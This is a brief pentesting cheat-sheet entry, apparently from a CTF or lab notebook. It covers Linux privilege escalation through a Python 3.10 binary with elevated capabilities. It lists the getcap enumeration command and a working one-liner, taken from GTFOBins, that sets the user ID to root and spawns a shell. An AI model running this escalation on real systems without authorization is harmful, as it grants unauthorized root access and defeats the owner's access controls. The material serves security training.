---
icon: user-lock
---

# Capabilities (Python3.10) - Linux Privilege Escalation

If we filter through the capabilities, Python 3.10 appears:

```bash
getcap -r / 2>/dev/null
```

We use the [gtfobins](https://gtfobins.github.io/#+capabilities) website for help.

<figure><img src="../../../.gitbook/assets/Pasted image 20231127221330.png" alt=""><figcaption></figcaption></figure>

<pre class="language-bash"><code class="lang-bash"><strong>python3.10 -c 'import os; os.setuid(0); os.system("/bin/sh")'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/Pasted image 20231126000503.png" alt=""><figcaption></figcaption></figure>
